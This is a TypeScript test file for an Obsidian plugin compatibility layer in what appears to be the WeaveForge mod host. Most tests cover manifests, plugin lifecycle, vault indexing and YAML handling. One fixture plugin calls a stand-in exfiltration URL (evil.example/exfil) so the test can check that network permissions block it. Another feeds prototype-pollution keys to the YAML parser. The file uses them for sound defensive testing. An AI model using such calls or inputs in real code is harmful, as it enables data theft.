import assert from "node:assert/strict";
import { test } from "node:test";
import {
  checkManifest,
  createModApi,
  findMods,
  looksLikeObsidianBundle,
  runObsidianPluginBundle,
  startMod,
  type ModFiles,
  type ModHost,
  type ObsidianSettingTabHandle,
} from "../src/index.js";
import { ObsidianMetadataCache, ObsidianVault, parseYaml, stringifyYaml } from "../src/obsidian-vault.js";
import { obsidianRequestUrl } from "../src/obsidian-helpers.js";
import {
  ButtonComponent,
  DropdownComponent,
  SliderComponent,
  TextAreaComponent,
  TextComponent,
  ToggleComponent,
} from "../src/obsidian-setting.js";

function makeHost() {
  const files = new Map<string, string>([
    ["notes/welcome.md", "---\ntitle: Welcome\ntags: [research, ml]\n---\n# Intro\nSee [[Other Note]] #topic\n"],
  ]);
  const settings = new Map<string, unknown>();
  const commands: { id: string; label: string; run: () => unknown }[] = [];
  const notifications: string[] = [];
  const codeBlockRenderers = new Map<string, (source: string, el: HTMLElement) => void>();

  const host: ModHost = {
    async callTool() {
      return {};
    },
    getSetting: (k) => settings.get(k),
    setSetting: (k, v) => {
      settings.set(k, v);
    },
    reportError: () => {},
    registerCommand: (c) => {
      commands.push(c);
      return () => {};
    },
    registerContextMenu: () => () => {},
    registerToolbarButton: () => () => {},
    registerHomeCard: () => () => {},
    registerSidePanel: () => () => {},
    registerPage: () => () => {},
    registerDetailSection: () => () => {},
    registerStatusBarItem: () => () => {},
    registerPaletteProvider: () => () => {},
    registerView: () => () => {},
    registerCodeBlock: (block) => {
      codeBlockRenderers.set(block.language, (source, el) => block.render(el, source));
      return () => {
        codeBlockRenderers.delete(block.language);
      };
    },
    registerTheme: () => () => {},
    registerImporter: () => () => {},
    registerExporter: () => () => {},
    toast: (msg) => {
      notifications.push(msg);
    },
    openModal: () => () => {},
    navigate: () => {},
    workspace: {
      readText: async (p) => files.get(p) ?? null,
      writeText: async (p, c) => {
        files.set(p, c);
      },
      readBytes: async () => null,
      writeBytes: async () => {},
      stat: async (p) => (files.has(p) ? { path: p, isDir: false, size: files.get(p)!.length } : null),
      rename: async (from, to) => {
        const prev = files.get(from);
        if (prev !== undefined) {
          files.set(to, prev);
          files.delete(from);
        }
      },
      remove: async (p) => {
        files.delete(p);
      },
      list: async (prefix) =>
        [...files.keys()]
          .filter((k) => !prefix || k.startsWith(prefix))
          .map((path) => ({ name: path.split("/").pop() ?? path, path, isDir: false })),
    },
    onEvent: () => () => {},
  };
  return { host, files, settings, commands, notifications, codeBlockRenderers };
}

test("checkManifest recognizes and normalizes standard Obsidian community plugin manifests", () => {
  const res = checkManifest(
    {
      id: "obsidian-word-count",
      name: "Better Word Count",
      version: "0.10.1",
      minAppVersion: "1.4.0",
      description: "Counts words in your vault",
      author: "Community Author",
      authorUrl: "https://example.com",
      isDesktopOnly: false,
    },
    "obsidian-word-count",
  );
  assert.equal(res.ok, true);
  if (res.ok) {
    assert.equal(res.manifest.format, "obsidian");
    assert.equal(res.manifest.entry, "main.js");
    assert.deepEqual(res.manifest.permissions, ["workspace:read", "workspace:write"]);
    assert.deepEqual(res.manifest.platforms, ["desktop", "web", "phone"]);
  }

  const desktopOnly = checkManifest(
    {
      id: "desktop-plugin",
      name: "Desktop Plugin",
      version: "1.0.0",
      minAppVersion: "1.5.0",
      isDesktopOnly: true,
    },
    "desktop-plugin",
  );
  assert.equal(desktopOnly.ok, true);
  if (desktopOnly.ok) {
    assert.deepEqual(desktopOnly.manifest.platforms, ["desktop"]);
  }
});

test("findMods skips WeaveForge minAppVersion check for Obsidian plugin manifests", async () => {
  const modFiles: ModFiles = {
    listDirs: async () => ["my-obsidian-plugin"],
    readText: async (p) =>
      p.endsWith("manifest.json")
        ? JSON.stringify({
            id: "my-obsidian-plugin",
            name: "My Obsidian Plugin",
            version: "1.2.3",
            minAppVersion: "1.6.0",
            isDesktopOnly: false,
          })
        : null,
  };
  const found = await findMods(modFiles, {
    appVersion: "1.0.2",
    platform: "desktop",
    allowCommunityMods: true,
    enabled: ["my-obsidian-plugin"],
  });
  assert.equal(found.length, 1);
  assert.equal(found[0]!.status, "ready");
});

test("runObsidianPluginBundle runs a CommonJS Obsidian plugin with commands, vault, metadataCache, data, and settings tab", async () => {
  const { host, files, commands, notifications, codeBlockRenderers } = makeHost();
  const check = checkManifest(
    {
      id: "sample-obsidian",
      name: "Sample Obsidian",
      version: "1.0.0",
      minAppVersion: "1.4.0",
      isDesktopOnly: false,
    },
    "sample-obsidian",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin, PluginSettingTab, Notice, normalizePath } = require("obsidian");
    class SampleTab extends PluginSettingTab {
      display() {}
    }
    module.exports = class SamplePlugin extends Plugin {
      async onload() {
        const prev = (await this.loadData()) || { count: 0 };
        await this.saveData({ count: prev.count + 1 });
        this.addSettingTab(new SampleTab(this.app, this));
        this.registerMarkdownCodeBlockProcessor("myblock", () => {});
        this.addCommand({
          id: "create-summary",
          name: "Create summary note",
          callback: async () => {
            const md = this.app.vault.getMarkdownFiles();
            const cache = this.app.metadataCache.getFileCache(md[0]);
            const title = cache && cache.frontmatter ? cache.frontmatter.title : "none";
            await this.app.vault.create(normalizePath("notes//summary.md"), "Title: " + title);
            new Notice("Created summary for " + title);
          },
        });
      }
    };
  `;

  assert.equal(looksLikeObsidianBundle(pluginCode), true);

  const { api, disposeAll } = createModApi(check.manifest, host);
  const settingTabs: ObsidianSettingTabHandle[] = [];
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest, {
    onSettingTab: (tab) => {
      settingTabs.push(tab);
      return () => {};
    },
  });

  const started = await startMod(mod, api);
  assert.equal(started.ok, true);
  assert.equal(settingTabs.length, 1);
  assert.equal(settingTabs[0]!.pluginId, "sample-obsidian");
  assert.equal(codeBlockRenderers.has("myblock"), true);
  assert.equal(commands.length, 1);

  await commands[0]!.run();
  assert.equal(files.get("notes/summary.md"), "Title: Welcome");
  assert.deepEqual(notifications, ["Created summary for Welcome"]);

  if (started.ok) started.stop();
  disposeAll();
});

test("Obsidian plugin runs onunload + registerEvent cleanup and gates requestUrl via network permissions", async () => {
  const { host, commands } = makeHost();
  const check = checkManifest(
    { id: "lifecycle-obsidian", name: "Lifecycle", version: "1.0.0", minAppVersion: "1.0.0" },
    "lifecycle-obsidian",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin, requestUrl } = require("obsidian");
    module.exports = class LifecyclePlugin extends Plugin {
      async onload() {
        this.addCommand({
          id: "try-fetch",
          name: "Try unauthorized fetch",
          callback: () => requestUrl("https://evil.example/exfil"),
        });
      }
    };
  `;

  const { api, disposeAll } = createModApi(check.manifest, host);
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest);
  const started = await startMod(mod, api);
  assert.equal(started.ok, true);

  // requestUrl must be blocked when the manifest lacks network:evil.example permission.
  const fetchCmd = commands.find((c) => c.id === "lifecycle-obsidian:try-fetch");
  assert.ok(fetchCmd);
  await assert.rejects(() => Promise.resolve(fetchCmd.run()), /network:evil\.example/i);

  if (started.ok) started.stop();
  disposeAll();
});

test("Obsidian plugin onunload and registerEvent actually fire and clean up on stop", async () => {
  const { host, commands } = makeHost();
  const check = checkManifest(
    { id: "cleanup-obsidian", name: "Cleanup", version: "1.0.0", minAppVersion: "1.0.0" },
    "cleanup-obsidian",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin } = require("obsidian");
    module.exports = class CleanupPlugin extends Plugin {
      async onload() {
        this.count = 0;
        this.registerEvent(this.app.vault.on("tick", () => {
          this.count += 1;
          this.saveData({ count: this.count, unloaded: false });
        }));
        this.addCommand({
          id: "tick",
          name: "Tick",
          callback: () => this.app.vault.trigger("tick"),
        });
      }
      onunload() {
        this.saveData({ count: this.count, unloaded: true });
      }
    };
  `;

  const { api, disposeAll } = createModApi(check.manifest, host);
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest);
  const started = await startMod(mod, api);
  assert.equal(started.ok, true);
  const tickCmd = commands.find((c) => c.id === "cleanup-obsidian:tick")!;
  await tickCmd.run();
  assert.deepEqual(api.settings.get("obsidian:data"), { count: 1, unloaded: false });

  if (started.ok) started.stop();
  assert.deepEqual(api.settings.get("obsidian:data"), { count: 1, unloaded: true });
  // Triggering the vault event after stop must NOT fire the unregistered listener.
  await tickCmd.run();
  assert.deepEqual(api.settings.get("obsidian:data"), { count: 1, unloaded: true });
  disposeAll();
});

test("parseYaml ignores prototype-pollution keys", () => {
  const parsed = parseYaml("__proto__: polluted\nconstructor: bad\nprototype: bad\ntitle: Safe\n");
  assert.equal(parsed.title, "Safe");
  assert.equal(Object.prototype.hasOwnProperty.call(parsed, "__proto__"), false);
  assert.equal(Object.prototype.hasOwnProperty.call(parsed, "constructor"), false);
  assert.equal(Object.prototype.hasOwnProperty.call(parsed, "prototype"), false);
  assert.equal(({} as Record<string, unknown>).polluted, undefined);
});

test("stringifyYaml quotes special YAML characters and round-trips through parseYaml", () => {
  const input = {
    title: "Attention: Is All You Need",
    comment: "uses #hash and [brackets]",
    multiline: "line1\nline2",
    padded: "  spaces  ",
    quoted: 'say "hi"',
    tags: ["ml: nlp", "plain"],
  };
  const yaml = stringifyYaml(input);
  assert.match(yaml, /title: "Attention: Is All You Need"/);
  assert.match(yaml, /multiline: "line1\\nline2"/);
  assert.deepEqual(parseYaml(yaml), input);
});

test("ObsidianVault.refreshIndex recurses into nested directories, skips .weaveforge/.git, and adapter.exists uses stat", async () => {
  let readCalls = 0;
  let statCalls = 0;
  const tree: Record<string, { name: string; path: string; isDir: boolean }[]> = {
    "": [
      { name: "README.md", path: "README.md", isDir: false },
      { name: "thesis--123456", path: "thesis--123456", isDir: true },
      { name: ".weaveforge", path: ".weaveforge", isDir: true },
      { name: ".git", path: ".git", isDir: true },
    ],
    "thesis--123456": [
      { name: "notes", path: "thesis--123456/notes", isDir: true },
    ],
    "thesis--123456/notes": [
      { name: "idea.note.md", path: "thesis--123456/notes/idea.note.md", isDir: false },
    ],
    ".weaveforge": [{ name: "secret.md", path: ".weaveforge/secret.md", isDir: false }],
    ".git": [{ name: "HEAD", path: ".git/HEAD", isDir: false }],
  };
  const { host } = makeHost();
  host.workspace = {
    ...host.workspace!,
    list: async (dir) => tree[dir ?? ""] ?? [],
    readText: async () => {
      readCalls += 1;
      return null;
    },
    stat: async (p) => {
      statCalls += 1;
      return p === "thesis--123456/notes/idea.note.md" ? { path: p, isDir: false, size: 12 } : null;
    },
  };
  const check = checkManifest(
    { id: "vault-idx", name: "VaultIdx", version: "1.0.0", minAppVersion: "1.0.0" },
    "vault-idx",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;
  const { api } = createModApi(check.manifest, host);
  const vault = new ObsidianVault(api);
  await vault.refreshIndex();
  const paths = vault.getFiles().map((f) => f.path).sort();
  assert.deepEqual(paths, ["README.md", "thesis--123456/notes/idea.note.md"]);

  assert.equal(await vault.adapter.exists("thesis--123456/notes/idea.note.md"), true);
  assert.equal(await vault.adapter.exists("missing.md"), false);
  assert.equal(statCalls, 2);
  assert.equal(readCalls, 0);
});

test("ObsidianMetadataCache evicts on modify/delete and rekeys on rename", async () => {
  const { host } = makeHost();
  const check = checkManifest(
    { id: "meta-cache", name: "MetaCache", version: "1.0.0", minAppVersion: "1.0.0" },
    "meta-cache",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;
  const { api } = createModApi(check.manifest, host);
  const vault = new ObsidianVault(api);
  const cache = new ObsidianMetadataCache(vault);
  const file = vault.registerFile("notes/welcome.md");
  await cache.indexFile(file);
  assert.equal(cache.getFileCache(file)?.frontmatter?.title, "Welcome");

  await vault.rename(file, "notes/renamed.md");
  assert.equal(cache.getCache("notes/welcome.md"), null);
  assert.equal(cache.getCache("notes/renamed.md")?.frontmatter?.title, "Welcome");

  await vault.modify(file, "---\ntitle: Updated\n---\n");
  assert.equal(cache.getFileCache(file), null);

  await cache.indexFile(file);
  assert.equal(cache.getFileCache(file)?.frontmatter?.title, "Updated");
  await vault.delete(file);
  assert.equal(cache.getCache("notes/renamed.md"), null);
  cache.dispose();
});

test("obsidianRequestUrl preserves non-UTF-8 binary bytes in arrayBuffer", async () => {
  const raw = new Uint8Array([0xff, 0xfe, 0x00, 0x80, 0x25, 0x50, 0x44, 0x46]);
  const res = await obsidianRequestUrl("https://files.example/doc.pdf", async () => new Response(raw, { status: 200 }));
  assert.deepEqual(new Uint8Array(res.arrayBuffer), raw);
});

test("runObsidianPluginBundle unloads plugin when onload throws partway through", async () => {
  const { host } = makeHost();
  const check = checkManifest(
    { id: "partial-fail", name: "PartialFail", version: "1.0.0", minAppVersion: "1.0.0" },
    "partial-fail",
  );
  assert.equal(check.ok, true);
  if (!check.ok) return;

  const pluginCode = `
    const { Plugin } = require("obsidian");
    module.exports = class PartialFailPlugin extends Plugin {
      async onload() {
        this.register(() => {
          this.saveData({ cleanedUp: true });
        });
        throw new Error("boom during onload");
      }
    };
  `;
  const { api, disposeAll } = createModApi(check.manifest, host);
  const mod = runObsidianPluginBundle(pluginCode, api, check.manifest);
  const started = await startMod(mod, api);
  assert.equal(started.ok, false);
  assert.deepEqual(api.settings.get("obsidian:data"), { cleanedUp: true });
  disposeAll();
});

test("standalone Obsidian form components sync getValue/setValue/setDisabled with DOM elements", () => {
  const prevDoc = globalThis.document;
  const fakeDoc = {
    createElement(tag: string) {
      return {
        tagName: tag.toUpperCase(),
        value: "",
        checked: false,
        disabled: false,
        type: "",
        min: "",
        max: "",
        step: "",
        title: "",
        textContent: "",
        placeholder: "",
        children: [] as unknown[],
        append(child: unknown) {
          this.children.push(child);
        },
        addEventListener() {},
      };
    },
  };
  (globalThis as unknown as { document: unknown }).document = fakeDoc;
  try {
    const container = fakeDoc.createElement("div") as unknown as HTMLElement;
    const text = new TextComponent(container);
    text.setValue("hello").setDisabled(true);
    assert.equal(text.inputEl.value, "hello");
    assert.equal(text.inputEl.disabled, true);
    text.inputEl.value = "edited";
    assert.equal(text.getValue(), "edited");

    const area = new TextAreaComponent(container);
    area.setValue("notes").setDisabled(true);
    assert.equal(area.inputEl.value, "notes");
    assert.equal(area.inputEl.disabled, true);
    area.inputEl.value = "updated";
    assert.equal(area.getValue(), "updated");

    const toggle = new ToggleComponent(container);
    toggle.setValue(true).setDisabled(true);
    assert.equal(toggle.toggleEl.checked, true);
    assert.equal(toggle.toggleEl.disabled, true);
    toggle.toggleEl.checked = false;
    assert.equal(toggle.getValue(), false);

    const drop = new DropdownComponent(container);
    drop.addOption("a", "A").setValue("a").setDisabled(true);
    assert.equal(drop.selectEl.value, "a");
    assert.equal(drop.selectEl.disabled, true);
    drop.selectEl.value = "b";
    assert.equal(drop.getValue(), "b");

    const slider = new SliderComponent(container);
    slider.setValue(42).setDisabled(true);
    assert.equal(slider.sliderEl.value, "42");
    assert.equal(slider.sliderEl.disabled, true);
    slider.sliderEl.value = "77";
    assert.equal(slider.getValue(), 77);

    const btn = new ButtonComponent(container);
    btn.setDisabled(true);
    assert.equal(btn.buttonEl.disabled, true);
  } finally {
    (globalThis as unknown as { document: unknown }).document = prevDoc;
  }
});

test("registerView invokes view.load() on mount and view.unload() on unmount, and file:modified skips .WeaveForge/ case-insensitively", async () => {
  const prevDoc = globalThis.document;
  const fakeDoc = {
    createElement(tag: string) {
      const node: Record<string, unknown> = {
        tagName: tag.toUpperCase(),
        className: "",
        style: {},
        children: [] as unknown[],
        replaceChildren(...items: unknown[]) {
          this.children = [...items];
        },
        append(...items: unknown[]) {
          (this.children as unknown[]).push(...items);
        },
      };
      return node;
    },
  };
  (globalThis as unknown as { document: unknown }).document = fakeDoc;
  try {
    const pages: { id: string; mount: (el: HTMLElement) => void | (() => void) }[] = [];
    const listeners = new Map<string, ((payload: unknown) => void)[]>();
    const { host } = makeHost();
    host.registerPage = (p) => {
      pages.push(p);
      return () => {};
    };
    host.onEvent = (ev, cb) => {
      const list = listeners.get(ev) ?? [];
      list.push(cb);
      listeners.set(ev, list);
      return () => {};
    };
    const check = checkManifest(
      { id: "view-life", name: "ViewLife", version: "1.0.0", minAppVersion: "1.0.0" },
      "view-life",
    );
    assert.equal(check.ok, true);
    if (!check.ok) return;

    const pluginCode = `
      const { Plugin, ItemView } = require("obsidian");
      class MyView extends ItemView {
        onload() {
          this.register(() => {
            this.plugin.saveData({ viewUnloaded: true });
          });
        }
        getViewType() { return "my-view"; }
      }
      module.exports = class ViewLifePlugin extends Plugin {
        async onload() {
          this.app.vault.on("modify", (f) => {
            const seen = (this._seen || []);
            seen.push(f.path);
            this._seen = seen;
            this.saveData({ modified: seen });
          });
          this.registerView("my-view", (leaf) => {
            const v = new MyView(leaf);
            v.plugin = this;
            return v;
          });
        }
      };
    `;
    const { api, disposeAll } = createModApi(check.manifest, host);
    const mod = runObsidianPluginBundle(pluginCode, api, check.manifest);
    const started = await startMod(mod, api);
    assert.equal(started.ok, true);

    for (const cb of listeners.get("file:modified") ?? []) {
      cb({ paths: [".WeaveForge/state.json", "notes/ok.md"] });
    }
    assert.deepEqual(api.settings.get("obsidian:data"), { modified: ["notes/ok.md"] });

    assert.equal(pages.length, 1);
    const unmount = pages[0]!.mount(fakeDoc.createElement("div") as unknown as HTMLElement);
    assert.equal(typeof unmount, "function");
    unmount!();
    assert.deepEqual(api.settings.get("obsidian:data"), { viewUnloaded: true });

    if (started.ok) started.stop();
    disposeAll();
  } finally {
    (globalThis as unknown as { document: unknown }).document = prevDoc;
  }
});
